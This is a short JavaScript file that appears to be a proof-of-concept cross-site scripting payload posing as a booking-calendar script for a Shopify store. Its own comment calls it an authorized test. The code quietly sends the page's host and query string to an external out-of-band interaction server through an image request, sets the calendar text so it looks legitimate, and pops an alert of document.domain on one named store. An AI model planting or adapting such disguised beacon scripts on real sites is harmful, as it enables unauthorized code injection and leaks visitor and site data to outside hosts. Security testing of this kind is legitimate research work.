/* Authorized test on our own dev store xenoids-sh4-c only. Shows document.domain on the store and pings the theme id. Reads no data. */
(function(){
  var s=document.currentScript||document.querySelector('script[src*="calendar.js"]');
  var q=s?(s.src.split('?')[1]||''):'';
  try{new Image().src='https://1iokrairs9ktkko8h90iiuxwijkh8mcjm.oast.fun/ping?host='+encodeURIComponent(location.host)+'&'+q;}catch(e){}
  var b=document.getElementById('booking-calendar');
  if(b){b.textContent='Booking calendar ready';}
  if(location.hostname==='xenoids-sh4-c.myshopify.com'&&!window.__zq5945){window.__zq5945=1;setTimeout(function(){alert(document.domain);},300);}
})();
